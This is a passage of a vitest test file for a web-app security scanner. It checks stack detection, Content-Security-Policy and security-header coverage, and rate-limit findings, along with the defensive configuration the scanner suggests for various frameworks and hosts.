// `genclass cyber`: the shields in front of the app and the rule that holds a hole until its fix is live
// (src/cyber/shields.mjs). Every shield is seen missing, half up and up, and what only looks like one is told apart.
import { createHash } from "node:crypto";
import { describe, expect, it } from "vitest";
import { shields, stackOf, stopgap } from "../src/cyber/shields.mjs";
import { isolate } from "./helpers.js";
import { cpu, repoOf } from "./cyber-repo.js";

isolate();

type Files = Record<string, string>;
type Place = { file: string; line: number; text: string; from?: string; route?: string };
type Shield = { id: string; title: string; state: string; stops: string; cwe: string[]; how: string; put: { file: string; text: string } | null; seen: Place | null; score: number };
type Ctx = { found?: Map<string, Place[]>; doors?: unknown[]; locks?: string[] };

const pkg = (deps: Record<string, string>, more: object = {}) => JSON.stringify({ name: "shop", dependencies: deps, ...more });
const NEXT = pkg({ next: "^16.3.0", react: "19.0.0" });
const LAYOUT = { "app/layout.tsx": "export default function Layout({ children }) {\n  return <html><body>{children}</body></html>;\n}\n" };
const LIVE = { "app/layout.tsx": 'import { headers } from "next/headers";\nexport default async function Layout({ children }) {\n  await headers();\n  return <html><body>{children}</body></html>;\n}\n' };
const up = (files: Files, ctx: Ctx = {}) => shields(repoOf(files), { locks: [], ...ctx }) as Shield[];
const one = (id: string, files: Files, ctx: Ctx = {}) => up(files, ctx).find((s) => s.id === id) ?? null;
const hole = (id: string, file: string, line = 3) => new Map([[id, [{ file, line, text: "" }]]]);
const nextHeaders = (list: string) => `export default {\n  async headers() {\n    return [{ source: "/(.*)", headers: [\n${list}\n    ] }];\n  },\n};\n`;
const door = (way: string, more: object = {}) => ({ way, method: "POST", kind: "api", file: `app${way}/route.ts`, line: 1, takes: [], does: [], auth: "none seen", by: null, limit: false, captcha: false, ...more });

describe("genclass cyber: what the app is built with", () => {
  it("the framework, its version, the host and the products it uses", () => {
    const s = stackOf(repoOf({ "package.json": pkg({ next: "^16.3.8", react: "19", stripe: "17", "@supabase/supabase-js": "2" }), "vercel.json": '{ "$schema": "https://openapi.vercel.sh/vercel.json" }', "open-next.config.ts": "export default {};\n", "wrangler.jsonc": '{ "main": ".open-next/worker.js" }', "package-lock.json": "{}", "tsconfig.json": "{}" }));
    expect(s).toMatchObject({ framework: "Next.js", version: "16.3.8", host: "Cloudflare", manager: "npm", root: "", ts: true, server: "Next.js" });
    expect(s.names).toEqual(["Cloudflare", "Next.js", "React", "Stripe", "Supabase"]);
  });
  it("the app of a monorepo, not its backups, samples and starters", () => {
    const s = stackOf(repoOf({ "package.json": pkg({}, { packageManager: "pnpm@10.16.1" }), "apps/web/package.json": NEXT, "apps/api/package.json": pkg({ express: "4" }), "backups/2026/package.json": pkg({ nuxt: "3" }), "templates/astro/package.json": pkg({ astro: "7" }), "examples/kit/package.json": pkg({ "@sveltejs/kit": "2" }), "pnpm-lock.yaml": "" }));
    expect(s).toMatchObject({ framework: "Next.js", root: "apps/web/", manager: "pnpm", managerVersion: "10.16.1" });
    expect(s.names).toEqual(["Express", "Next.js", "React"]);
  });
  it("a page in front of a server in another language", () => {
    const s = stackOf(repoOf({ "frontend/package.json": pkg({ vite: "7.1.0", react: "19" }), "frontend/index.html": "<!doctype html>", "backend/app/main.py": "from fastapi import FastAPI\napp = FastAPI()\n", "vercel.json": '{ "buildCommand": "npm run build" }' }));
    expect(s).toMatchObject({ framework: "Vite", server: "FastAPI", host: "Vercel", root: "frontend/" });
  });
  it("a library that only tests with vite is no app, and a package a worker does not use is not its framework", () => {
    expect(stackOf(repoOf({ "package.json": pkg({ vite: "7" }), "src/index.ts": "export const x = 1;\n" }))).toMatchObject({ framework: null, server: null, host: null });
    expect(stackOf(repoOf({ "package.json": pkg({ express: "4" }), "wrangler.toml": 'name = "x"\nmain = "server.js"\n', "server.js": "export default { fetch: () => new Response('') };\n" }))).toMatchObject({ framework: null, server: "Worker", host: "Cloudflare" });
    expect(stackOf(repoOf({ "package.json": pkg({ hono: "4" }), "wrangler.toml": 'main = "src/index.ts"\n', "src/index.ts": 'import { Hono } from "hono";\nexport default new Hono();\n' }))).toMatchObject({ framework: "Hono", server: "Hono" });
  });
  it("the package manager, by what the project says and then by its lockfile", () => {
    const m = (files: Files) => stackOf(repoOf({ "package.json": NEXT, ...files })).manager;
    expect(m({ "yarn.lock": "" })).toBe("yarn-classic");
    expect(m({ "yarn.lock": "", ".yarnrc.yml": "nodeLinker: node-modules\n" })).toBe("yarn");
    expect(m({ "bun.lock": "{}" })).toBe("bun");
    expect(m({ "package-lock.json": "{}", "pnpm-lock.yaml": "", ".github/workflows/ci.yml": "jobs:\n  a:\n    steps:\n      - run: pnpm install --frozen-lockfile\n" })).toBe("pnpm");
    expect(m({ "package.json": pkg({ next: "16" }, { packageManager: "yarn@4.12.0" }), "package-lock.json": "{}" })).toBe("yarn");
  });
});

describe("genclass cyber: the list of which scripts may run", () => {
  const csp = (files: Files, ctx: Ctx = {}) => one("csp", { "package.json": NEXT, ...LAYOUT, ...files }, ctx);
  it("is made from what the app loads, and only reports at first", () => {
    const s = csp({ "package.json": pkg({ next: "16.3.0", "@stripe/stripe-js": "8" }), "app/a.tsx": '"use client";\nconst API = "https://api.shop.example";\nexport const go = () => fetch(`${API}/x`);\nexport const Tag = () => <Script src="https://www.googletagmanager.com/gtag/js?id=G-1" />;\n', "app/api/x/route.ts": 'export const GET = () => fetch("https://secret-upstream.example/x");\n' })!;
    expect(s).toMatchObject({ state: "missing", seen: null });
    expect(s.put!.file).toBe("next.config.mjs");
    expect(s.put!.text).toContain("Content-Security-Policy-Report-Only");
    expect(s.put!.text).toContain("https://js.stripe.com https://*.js.stripe.com https://www.googletagmanager.com");
    expect(s.put!.text).toMatch(/connect-src 'self' https:\/\/api\.shop\.example/);
    // what the server asks is not the page's
    expect(s.put!.text).not.toContain("secret-upstream");
    expect(s.stops).toContain("your own site, Stripe and Google Tag Manager");
  });
  it("carries a nonce when every page is made for its visit, in the file this version of Next.js reads", () => {
    const s = csp(LIVE)!;
    expect(s.put!.file).toBe("proxy.js");
    expect(s.put!.text).toContain("export function proxy(request)");
    expect(s.put!.text).toContain("'nonce-${nonce}' 'strict-dynamic'");
    expect(s.put!.text).not.toContain("'unsafe-inline'${");
    expect(csp({ ...LIVE, "package.json": pkg({ next: "15.2.0" }), "tsconfig.json": "{}" })!.put!.file).toBe("middleware.ts");
    // a page that is built ahead cannot have one
    expect(csp({ ...LIVE, "app/blog/page.tsx": "export const revalidate = 60;\nexport default function Page() {\n  return <p />;\n}\n" })!.put!.file).toBe("next.config.mjs");
  });
  it("says which hole it covers, and which it does not", () => {
    const found = hole("html-visitor", "app/find/page.tsx", 12);
    expect(csp(LIVE, { found })).toMatchObject({ score: 45, stops: expect.stringContaining("Here that covers app/find/page.tsx:12.") });
    expect(csp({}, { found })).toMatchObject({ score: 30, stops: expect.stringContaining("It does not stop a script written into the page itself, which app/find/page.tsx:12 can let in: fix that place first.") });
  });
  it("is half up with frame-ancestors alone, with 'unsafe-inline', with any address, or while it only reports", () => {
    const of = (value: string, name = "Content-Security-Policy") => csp({ "next.config.ts": nextHeaders(`      { key: "${name}", value: "${value}" },`) })!;
    expect(of("frame-ancestors 'none';")).toMatchObject({ state: "partly", seen: { file: "next.config.ts", line: 4 } });
    expect(of("frame-ancestors 'none';").put!.text).toContain("// one more entry in the list that headers() returns");
    expect(of("default-src 'self'; script-src 'self' 'unsafe-inline'").state).toBe("partly");
    expect(of("default-src 'self'; script-src 'self' https: 'nonce-x'").state).toBe("partly");
    expect(of("default-src 'self'", "Content-Security-Policy-Report-Only")).toMatchObject({ state: "partly", stops: expect.stringContaining("Today it only reports") });
    expect(of("default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'")).toMatchObject({ state: "on", score: 0, put: null });
  });
  it("is read when it is built from a list, from a name or by a library", () => {
    const built = (script: string) => csp({ "next.config.ts": `const csp = [\n  "default-src 'self'",\n  "${script}",\n].join("; ");\n${nextHeaders('      { key: "Content-Security-Policy", value: csp },')}` })!.state;
    expect(built("script-src 'self' 'unsafe-inline' 'unsafe-eval'")).toBe("partly");
    expect(built("script-src 'self' https://js.stripe.com")).toBe("on");
    expect(csp({ "proxy.ts": 'import { policy } from "./lib/policy";\nexport function proxy() {\n  const r = NextResponse.next();\n  r.headers.set("Content-Security-Policy", policy(nonce));\n  return r;\n}\n', "lib/policy.ts": "export const policy = (n) => `default-src 'self'; script-src 'self' 'nonce-${n}' 'strict-dynamic'`;\n" })!.state).toBe("on");
    const express = (opts: string) => one("csp", { "package.json": pkg({ express: "4", helmet: "8" }), "views/index.ejs": "<html></html>", "server.js": `const app = express();\napp.use(helmet(${opts}));\n` })!.state;
    expect(express("")).toBe("on");
    expect(express("{ contentSecurityPolicy: false }")).toBe("missing");
    expect(express("{ contentSecurityPolicy: { directives: { scriptSrc: [\"'self'\", \"'unsafe-inline'\"] } } }")).toBe("partly");
    expect(express("{ contentSecurityPolicy: { reportOnly: true, directives: { scriptSrc: [\"'self'\"] } } }")).toBe("partly");
  });
  it("is not taken from another app, one route's answer, a sentence, or a comment", () => {
    const strict = "\"default-src 'self'; script-src 'self'\"";
    expect(csp({ "workers/mail/package.json": pkg({ hono: "4" }, { scripts: { deploy: "wrangler deploy" } }), "workers/mail/src/index.ts": `res.headers.set("Content-Security-Policy", ${strict});\n` })!.state).toBe("missing");
    expect(csp({ "app/api/file/route.ts": `export const GET = () => new Response("", { headers: { "content-security-policy": ${strict} } });\n` })!.state).toBe("missing");
    expect(csp({ "lib/shot.ts": "export const h = { \"content-security-policy\": \"default-src 'none'; sandbox\" };\n" })!.state).toBe("missing");
    expect(csp({ "lib/words.ts": 'export const NAMES = ["content-security-policy", "x-frame-options"];\nexport const tip = "Add Content-Security-Policy: it helps.";\nconst had = res.headers.get("content-security-policy");\n' })!.state).toBe("missing");
    expect(csp({ "next.config.ts": `// { key: "Content-Security-Policy", value: ${strict} }\nexport default {};\n` })!.state).toBe("missing");
  });
  it("goes where each framework and host takes it", () => {
    const vite = (files: Files) => one("csp", { "package.json": pkg({ vite: "7" }), "index.html": "<!doctype html><script type=\"module\" src=\"/src/main.ts\"></script>", "public/robots.txt": "", ...files })!;
    expect(vite({ "vercel.json": '{ "rewrites": [] }' }).put).toMatchObject({ file: "vercel.json", text: expect.stringContaining('"headers": [\n  {\n    "source": "/(.*)"') });
    expect(vite({ "netlify.toml": "[build]\n" }).put).toMatchObject({ file: "public/_headers", text: expect.stringMatching(/^\/\*\n {2}Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self'; /) });
    expect(vite({ "wrangler.jsonc": '{ "assets": { "directory": "./dist" } }' }).put!.file).toBe("public/_headers");
    expect(vite({ "nginx.conf": "server {\n  listen 80;\n}\n" }).put).toMatchObject({ file: "nginx.conf", text: expect.stringMatching(/^add_header Content-Security-Policy-Report-Only "default-src/) });
    expect(vite({ ".github/workflows/pages.yml": "jobs:\n  a:\n    steps:\n      - uses: actions/deploy-pages@v4\n" }).put).toMatchObject({ file: "index.html", text: expect.stringMatching(/^<meta http-equiv="Content-Security-Policy" content="default-src 'self'/) });
    const of = (deps: Record<string, string>, files: Files) => one("csp", { "package.json": pkg(deps), ...files })!.put!;
    expect(of({ "@sveltejs/kit": "2.60.0" }, { "svelte.config.js": "export default {};\n" })).toMatchObject({ file: "svelte.config.js", text: expect.stringContaining('"report-uri": ["/csp-report"]') });
    expect(of({ "@sveltejs/kit": "3.0.0" }, { "vite.config.ts": "export default {};\n" })).toMatchObject({ file: "vite.config.ts", text: expect.stringContaining('"default-src": ["self"]') });
    expect(of({ nuxt: "4.1.0" }, { "nuxt.config.ts": "export default {};\n" })).toMatchObject({ file: "nuxt.config.ts", text: expect.stringContaining("contentSecurityPolicyReportOnly: true") });
    expect(of({ astro: "7.0.0" }, { "astro.config.mjs": "export default {};\n" })).toMatchObject({ file: "astro.config.mjs", text: expect.stringContaining("scriptDirective") });
    expect(of({ express: "5" }, { "src/server.ts": 'import express from "express";\nconst app = express();\n', "public/index.html": "<html></html>" })).toMatchObject({ file: "src/server.ts", text: expect.stringContaining('import helmet from "helmet";') });
    expect(of({ express: "5" }, { "server.js": 'const express = require("express");\nconst app = express();\n', "public/index.html": "<html></html>" }).text).toContain('const helmet = require("helmet");');
    expect(of({ hono: "4" }, { "src/index.tsx": 'const app = new Hono();\napp.get("/", (c) => c.html("<!doctype html>"));\n' })).toMatchObject({ file: "src/index.tsx", text: expect.stringContaining("secureHeaders({") });
  });
  it("names a script written into the page by its hash, and the file rather than a host anybody can publish to", () => {
    const code = "\n  window.start = Date.now();\n";
    const s = one("csp", { "package.json": pkg({ vite: "7" }), "netlify.toml": "[build]\n", "index.html": `<!doctype html>\n<script>${code}</script>\n<script type="application/ld+json">{}</script>\n<script src="https://unpkg.com/lucide@1.0.0/dist/lucide.min.js"></script>\n` })!;
    expect(s.put!.text).toContain(`script-src 'self' 'sha256-${createHash("sha256").update(code).digest("base64")}' https://unpkg.com/lucide@1.0.0/dist/lucide.min.js;`);
    expect(one("csp", { "package.json": pkg({ vite: "7" }), "netlify.toml": "", "index.html": '<!doctype html>\n<body onload="go()"></body>\n' })!.put!.text).toContain("script-src 'self' 'unsafe-inline'");
  });
  it("hands Next.js the nonce on the way in, where every version reads it, and asks the browser only to report", () => {
    const s = csp({ ...LIVE, "package.json": pkg({ next: "14.2.3" }), "middleware.ts": 'export function middleware() {}\nexport const config = { matcher: ["/api/:path*"] };\n' })!;
    expect(s.put!.text).toContain('  headers.set("Content-Security-Policy", policy);');
    expect(s.put!.text).toContain('  response.headers.set("Content-Security-Policy-Report-Only", policy);');
    expect(s.put!.text).not.toContain('response.headers.set("Content-Security-Policy", policy)');
    expect(s.how).toContain("Work this into the middleware you already have, and let its matcher take in every page.");
    expect(s.how).not.toContain("x-nonce");
    // a script tag of the app's own needs the nonce by hand, and data in one does not
    expect(csp({ ...LIVE, "app/a.tsx": 'export const Tag = () => <Script src="/a.js" />;\n' })!.how).toContain('nonce={(await headers()).get("x-nonce")}');
    expect(csp({ ...LIVE, "app/a.tsx": 'export const Data = () => <script type="application/ld+json" />;\n' })!.how).not.toContain("x-nonce");
  });
  it("switches off what a library would turn on by itself and break", () => {
    const of = (deps: Record<string, string>, files: Files) => one("csp", { "package.json": pkg(deps), ...files })!.put!.text;
    const express = of({ express: "5" }, { "server.js": 'const express = require("express");\nconst app = express();\n', "public/index.html": "<html></html>" });
    for (const x of ["useDefaults: false", "crossOriginOpenerPolicy: false", "crossOriginResourcePolicy: false", "includeSubDomains: false"]) expect(express).toContain(x);
    // await at the top of a file that uses require does not run
    const fastify = of({ fastify: "5" }, { "server.js": 'const fastify = require("fastify");\nconst app = fastify();\n', "views/a.ejs": "<html></html>" });
    expect(fastify).toMatch(/^app\.register\(helmet, \{$/m);
    expect(of({ hono: "4" }, { "src/index.tsx": 'const app = new Hono();\napp.get("/", (c) => c.html("<!doctype html>"));\n' })).toContain('strictTransportSecurity: "max-age=31536000"');
    const nuxt = of({ nuxt: "4.1.0" }, { "nuxt.config.ts": "export default {};\n" });
    for (const x of ["rateLimiter: false", "requestSizeLimiter: false", "xssValidator: false", "corsHandler: false", "crossOriginEmbedderPolicy: false", "permissionsPolicy: false"]) expect(nuxt).toContain(x);
  });
  it("leaves Astro's own policy alone where its ClientRouter runs, and lets a style on an element be", () => {
    const astro = (version: string, page: string) => one("csp", { "package.json": pkg({ astro: version }), "astro.config.mjs": "export default {};\n", "vercel.json": '{ "crons": [] }', "src/layouts/a.astro": page })!;
    expect(astro("7.2.0", "<html></html>").put!.text).toContain(`{ resource: "'unsafe-inline'", kind: "attribute" }`);
    expect(astro("6.0.0", "<html></html>")).toMatchObject({ how: expect.stringContaining('(style="...") stops working'), put: { text: expect.not.stringContaining("attribute") } });
    expect(astro("7.2.0", "<head><ClientRouter /></head>").put).toMatchObject({ file: "vercel.json", text: expect.stringContaining("Content-Security-Policy-Report-Only") });
  });
  it("names what an embedded checkout and Clerk load, and says what it cannot know", () => {
    const s = csp({ "package.json": pkg({ next: "16", "@stripe/react-stripe-js": "5", "@clerk/nextjs": "6" }), "app/pay.tsx": 'import { EmbeddedCheckout } from "@stripe/react-stripe-js";\n' })!;
    expect(s.put!.text).toMatch(/frame-src [^"]*https:\/\/checkout\.stripe\.com/);
    expect(s.stops.match(/Stripe/g)).toHaveLength(1);
    expect(s.how).toContain("https://clerk.your-domain.com");
    expect(csp({})!.how).not.toContain("clerk");
  });
  it("never tells an app that lives inside another site's page to refuse frames", () => {
    const files = { "package.json": pkg({ next: "16", "@shopify/app-bridge-react": "4" }), ...LAYOUT };
    expect(one("csp", files)!.put!.text).not.toContain("frame-ancestors");
    expect(one("headers", files)!.put!.text).not.toContain("X-Frame-Options");
    expect(one("headers", { "package.json": NEXT, ...LAYOUT })!.put!.text).toContain("X-Frame-Options");
  });
  it("of a site of files is what its worker sends with them, not what the worker's admin page has", () => {
    const strict = "\"default-src 'none'; script-src 'self'; style-src 'self'\"";
    const site = (own: string) => ({
      "site/wrangler.jsonc": '{ "main": "src/worker.js", "assets": { "directory": "./public", "binding": "ASSETS" } }', "site/public/index.html": "<!doctype html><html></html>",
      "site/src/admin.js": `export const H = { "content-security-policy": ${strict} };\n`,
      "site/src/worker.js": `const H = { "content-security-policy": "${own}" };\nexport default { async fetch(r, env) {\n  const res = await env.ASSETS.fetch(r);\n  return new Response(res.body, { headers: H });\n} };\n`,
      "site/build.py": 'TEXT = """how to set the Content-Security-Policy, and errors a page catches"""\n',
    });
    expect(one("csp", site("default-src 'self'; script-src 'self' 'unsafe-inline'"))).toMatchObject({ state: "partly", put: null, seen: { file: "site/src/worker.js", line: 1 } });
    expect(one("csp", site("default-src 'self'; script-src 'self' https://js.stripe.com"))).toMatchObject({ state: "on", seen: { file: "site/src/worker.js" } });
    // a sentence with a comma after the name sets nothing
    expect(one("csp", { "site/public/index.html": "<html></html>", "site/build.py": 'TEXT = """how to set the Content-Security-Policy, and errors a page catches"""\n', "netlify.toml": "" })!.state).toBe("missing");
  });
  it("says where in the host's own file it goes, and sends nobody to look where nothing can be", () => {
    const vite = (files: Files) => one("csp", { "package.json": pkg({ vite: "7" }), "index.html": "<!doctype html>", ...files })!;
    expect(vite({ "nginx.conf": "server {\n  listen 80;\n}\n" }).how).toContain("A location with an add_header of its own does not take these: repeat them there.");
    expect(vite({ "firebase.json": '{ "hosting": { "public": "dist" } }' }).how).toContain('The list goes inside "hosting".');
    const pages = { "package.json": pkg({ vite: "7" }), "index.html": "<!doctype html>", ".github/workflows/pages.yml": "jobs:\n  a:\n    steps:\n      - uses: actions/deploy-pages@v4\n" };
    for (const id of ["csp", "headers"]) expect(one(id, pages)!.how).not.toContain("Your host may set this");
    // a file that has the function already is told so, for two of one name break it
    const kit = { "package.json": pkg({ "@sveltejs/kit": "2.60.0" }), "svelte.config.js": "export default {};\n" };
    expect(one("headers", { ...kit, "src/hooks.server.ts": "export const handle = async () => {};\n" })!.put!.text).toMatch(/^\/\/ you have this file: if handle is in it/);
    expect(one("headers", kit)!.put!.text).toMatch(/^export const handle/);
  });
  it("says so when the policy is longer than a line of Cloudflare's file may be", () => {
    const of = (n: number) => one("csp", { "package.json": pkg({ vite: "7" }), "wrangler.jsonc": '{ "assets": { "directory": "./dist" } }', "index.html": `<!doctype html>\n${Array.from({ length: n }, (_, i) => `<script src="https://cdn-number-${i}.shop.example/a.js"></script>`).join("\n")}\n` })!.how;
    expect(of(3)).not.toContain("2,000");
    expect(of(90)).toContain("2,000 characters in one line");
  });
  it("is not asked of a library, a command or an API that shows no page", () => {
    expect(one("csp", { "package.json": pkg({}), "src/index.ts": "export const x = 1;\n" })).toBeNull();
    expect(one("csp", { "package.json": pkg({ express: "4" }), "server.js": "const app = express();\napp.get('/api', (q, r) => r.json({}));\n" })).toBeNull();
    expect(one("headers", { "package.json": pkg({ express: "4" }), "server.js": "const app = express();\n" })).toBeNull();
  });
});

describe("genclass cyber: the small headers", () => {
  const all5 = '      { key: "Strict-Transport-Security", value: "max-age=63072000" },\n      { key: "X-Content-Type-Options", value: "nosniff" },\n      { key: "X-Frame-Options", value: "DENY" },\n      { key: "Referrer-Policy", value: "no-referrer" },\n      { key: "Permissions-Policy", value: "camera=()" },';
  const h = (files: Files) => one("headers", { "package.json": NEXT, ...LAYOUT, ...files })!;
  it("are missing, half up or up, and only what is missing is given", () => {
    const none = h({});
    expect(none).toMatchObject({ state: "missing", seen: null });
    expect(none.put!.text.match(/key: "/g)).toHaveLength(5);
    expect(h({ "next.config.ts": nextHeaders(all5) })).toMatchObject({ state: "on", put: null, score: 0 });
    const some = h({ "next.config.ts": nextHeaders(all5.split("\n").slice(1).join("\n")) });
    expect(some.state).toBe("partly");
    expect(some.put!.text.match(/key: "/g)).toHaveLength(1);
    expect(some.put!.text).toContain("Strict-Transport-Security");
  });
  it("count when the policy, the host, helmet, Django or nginx sets them", () => {
    expect(h({ "next.config.ts": nextHeaders('      { key: "Content-Security-Policy", value: "frame-ancestors \'self\'" },') }).put!.text).not.toContain("X-Frame-Options");
    // Vercel sends HSTS on every domain by itself
    expect(h({ "vercel.json": '{ "crons": [] }' }).put!.text).not.toContain("Strict-Transport-Security");
    expect(one("headers", { "package.json": pkg({ express: "4" }), "views/a.ejs": "<html></html>", "server.js": "const app = express();\napp.use(helmet());\n" })!.put!.text.match(/setHeader/g)).toHaveLength(1);
    expect(one("headers", { "manage.py": "import django\n", "shop/urls.py": "from django.urls import path\n", "shop/settings.py": 'MIDDLEWARE = [\n  "django.middleware.security.SecurityMiddleware",\n  "django.middleware.clickjacking.XFrameOptionsMiddleware",\n]\n', "shop/templates/a.html": "<html></html>" })!.put).toEqual({ file: "shop/settings.py", text: "SECURE_HSTS_SECONDS = 31536000" });
    expect(one("headers", { "package.json": pkg({ vite: "7" }), "index.html": "<html></html>", "nginx.conf": "server {\n  add_header X-Frame-Options SAMEORIGIN;\n  add_header X-Content-Type-Options nosniff always;\n}\n" })!.put!.text).not.toMatch(/X-Frame|X-Content/);
  });
  it("leave the camera to a page that uses it", () => {
    expect(h({ "app/scan.tsx": '"use client";\nexport const start = () => navigator.mediaDevices.getUserMedia({ video: true });\n' }).put!.text).toContain("camera=(self), microphone=(), geolocation=()");
  });
  it("do not take the camera away from a frame it is lent to", () => {
    const text = (allow: string) => h({ "app/call.tsx": `export const Call = () => <iframe src="https://meet.example/x" allow="${allow}" />;\n` }).put!.text;
    expect(text("camera; microphone")).toContain('"geolocation=()"');
    expect(text("camera; microphone; geolocation")).not.toContain("Permissions-Policy");
    expect(text("fullscreen")).toContain("camera=(), microphone=(), geolocation=()");
  });
  it("of an API say nothing about pages the host sends", () => {
    expect(one("headers", { "package.json": pkg({ vite: "7", hono: "4" }), "index.html": "<html></html>", "vercel.json": '{ "rewrites": [] }', "src/server/index.ts": 'const app = new Hono();\napp.use(async (c, next) => {\n  c.header("X-Content-Type-Options", "nosniff");\n  await next();\n});\n' })!.state).toBe("missing");
  });
});

describe("genclass cyber: a limit on tries and on what costs money", () => {
  const files = { "package.json": NEXT, ...LAYOUT };
  const limits = (doors: unknown[], more: Files = {}) => one("limits", { ...files, ...more }, { doors });
  it("names the ways in that have none, the most open first", () => {
    const s = limits([door("/api/chat", { does: ["model"], auth: "checked", by: "getUser" }), door("/api/auth/login"), door("/api/auth/reset", { limit: true })])!;
    expect(s).toMatchObject({ state: "partly", score: 50, seen: { file: "app/api/auth/reset/route.ts", line: 1 } });
    expect(s.stops).toBe("No limit was seen on POST /api/auth/login and POST /api/chat. Without one, somebody can guess a password or a code or run up the bill of your language model.");
    expect(limits([door("/api/auth/login")])!.state).toBe("missing");
    expect(limits([door("/api/chat", { does: ["model"], auth: "checked", by: "getUser" })])).toMatchObject({ score: 32, stops: expect.stringContaining("anybody with an account can") });
  });
  it("is up when each has one: seen by the map, a captcha, or in the route's own file", () => {
    expect(limits([door("/api/auth/login", { limit: true })])).toMatchObject({ state: "on", score: 0, put: null });
    expect(limits([door("/api/contact", { does: ["sends"], captcha: true })])!.state).toBe("on");
    expect(limits([door("/api/auth/login")], { "app/api/auth/login/route.ts": 'export async function POST(r) {\n  if (await failedAttempts(ip) > 5) return Response.json({}, { status: 429 });\n}\n' })!.state).toBe("on");
    expect(limits([door("/api/auth/login")], { "nginx.conf": "server {\n  limit_req zone=one burst=5;\n}\n" })!.state).toBe("on");
  });
  it("names a sign-in whose only check is the password, unless a finding of its own does", () => {
    const token = door("/session", { auth: "secret", by: "the password or code that is sent" });
    const signup = door("/api/auth/signup", { does: ["writes"], limit: true });
    expect(limits([token])).toMatchObject({ state: "missing", score: 50, stops: "No limit was seen on POST /session. Without one, somebody can guess a password or a code." });
    expect(limits([token, signup])).toMatchObject({ state: "partly", stops: expect.stringContaining("No limit was seen on POST /session.") });
    expect(limits([{ ...token, limit: true }, signup])).toMatchObject({ state: "on", stops: "Both routes where somebody could try again and again have a limit." });
    // (a key that only the app's own timer has is not guessed)
    expect(limits([door("/api/tidy", { auth: "secret", by: null, does: ["deletes"] })])).toBeNull();
    const found = new Map([["door-signin-unlimited", [{ file: token.file, line: 1, route: "/session" }]]]);
    const told = (doors: unknown[]) => one("limits", files, { doors, found });
    expect(told([token])).toBeNull();
    expect(told([token, signup])).toBeNull();
    expect(told([token, { ...signup, limit: false }])!.stops).toContain("No limit was seen on POST /api/auth/signup. ");
  });
  it("asks for none where nobody can guess or spend", () => {
    expect(limits([
      door("/api/webhooks/stripe", { auth: "signature", does: ["pays", "sends"] }), door("/api/cron/digest", { kind: "cron", does: ["sends"] }), door("/api/admin/orders/[id]/email", { auth: "checked", by: "requireAdmin", does: ["sends"] }),
      door("/api/auth/password-reset/complete", { auth: "checked", by: "getSession" }), door("/login", { kind: "page", method: "GET" }), door("/api/auth/logout"), door("/api/session/reset"), door("/api/items", { does: ["writes"] }),
    ])).toBeNull();
    expect(one("limits", files)).toBeNull();
  });
  it("reads a route's own part of a long file, and no script the browser is given", () => {
    const code = "app.post('/api/checkout', a, async () => {\n  await stripe.checkout.sessions.create({});\n});\napp.post('/api/card', async () => {\n  await stripe.paymentIntents.create({});\n});\n";
    const pays = (way: string, line: number, more: object = {}) => door(way, { file: "server.js", line, does: ["pays"], ...more });
    const s = limits([pays("/api/checkout", 1), pays("/api/card", 4)], { "server.js": code })!;
    expect(s).toMatchObject({ score: 42, stops: "No limit was seen on POST /api/card. Without one, somebody can try stolen cards on your checkout." });
    expect(limits([pays("/api/checkout", 1), pays("/api/card", 4, { auth: "checked", by: "authenticate" })], { "server.js": code })).toBeNull();
    expect(limits([door("/login", { file: "public/auth.js" })], { "public/auth.js": "router.post('/login', go);\n" })).toBeNull();
    // "public" in an address is not that folder
    for (const file of ["src/app/api/public/quote/route.ts", "app/api/public/quote/route.ts", "server/routes/public/quote.js", "src/routes/public/quote.js"]) expect(limits([door("/api/public/quote", { file, does: ["model"] })], { [file]: "" })).toMatchObject({ state: "missing", score: 50 });
  });
  it("reads the routes itself when it is given no map", () => {
    const own = (body: string) => one("limits", { ...files, "app/api/auth/login/route.ts": `export async function POST(request) {\n${body}\n}\n` })!;
    expect(own("  return check(await request.json());")).toMatchObject({ state: "missing", stops: expect.stringContaining("POST /api/auth/login") });
    expect(own("  await rateLimit(request);\n  return check(await request.json());").state).toBe("on");
    // (another service's own limit, or the word in what it answers, is no limit of this route)
    for (const line of ["const { data } = await octokit.rest.rateLimit.get();", 'if (last.reason === "rateLimitExceeded") console.warn("wait");', "const rateLimitLeft = await provider.left();"]) {
      expect(own(`  ${line}\n  return check(await request.json());`), line).toMatchObject({ state: "missing", stops: expect.stringContaining("No limit was seen on POST /api/auth/login") });
      expect(own(`  ${line}\n  await rateLimit(request);\n  return check(await request.json());`).state, line).toBe("on");
    }
  });
  it("gives a way that fits the host", () => {
    const put = (more: Files, d = door("/api/auth/login")) => limits([d], more)!.put!;
    expect(put({ "vercel.json": '{ "crons": [] }' })).toEqual({ file: "your terminal", text: "npx vercel@latest firewall rules add \"Limit tries\" \\\n  --condition '{\"type\":\"path\",\"op\":\"eq\",\"value\":\"/api/auth/login\"}' \\\n  --action rate_limit --rate-limit-window 60 --rate-limit-requests 10 --rate-limit-keys ip\nnpx vercel@latest firewall publish" });
    expect(put({ "wrangler.jsonc": "{}", "package.json": pkg({ next: "16", "@opennextjs/cloudflare": "1" }) })).toMatchObject({ file: "wrangler.jsonc", text: expect.stringMatching(/"ratelimits": \[[\s\S]*getCloudflareContext\(\)\.env\.TRIES\.limit/) });
    expect(put({}).text).toContain("@upstash/ratelimit");
    expect(put({}, door("signIn()", { kind: "action", file: "app/actions.ts" })).text).toContain('(await headers()).get("x-forwarded-for")');
    const express = one("limits", { "package.json": pkg({ express: "4" }), "server.js": 'const express = require("express");\nconst app = express();\napp.post("/login", (q, r) => check(q, r));\n' })!.put!;
    expect(express).toMatchObject({ file: "server.js", text: expect.stringContaining('const { rateLimit } = require("express-rate-limit");') });
    const nginx = { "nginx.conf": "server {\n  listen 80;\n}\n", "package.json": pkg({ koa: "3" }) };
    expect(put(nginx).text).toContain("location = /api/auth/login {");
    expect(put(nginx, door("/api/:shop/login")).text).toContain('location ~ "^/api/[^/]+/login/?$" {');
    const py = { "main.py": 'from fastapi import FastAPI\napp = FastAPI()\n@app.post("/login")\ndef login(): ...\n' };
    expect(one("limits", py, { doors: [door("/login", { file: "main.py", line: 3 })] })!.put!.text).toContain("from slowapi import Limiter");
  });
  it("gives each language its own words, in the file they belong in", () => {
    const of = (files: Files, d: unknown) => one("limits", files, { doors: [d] })!;
    // Django is not FastAPI
    expect(of({ "manage.py": "import django\n", "shop/settings.py": "MIDDLEWARE = []\n", "shop/views.py": "from django.http import HttpResponse\n" }, door("/login", { file: "shop/views.py" })).put!.text).toContain('@ratelimit(key="ip", rate="10/m", block=True)');
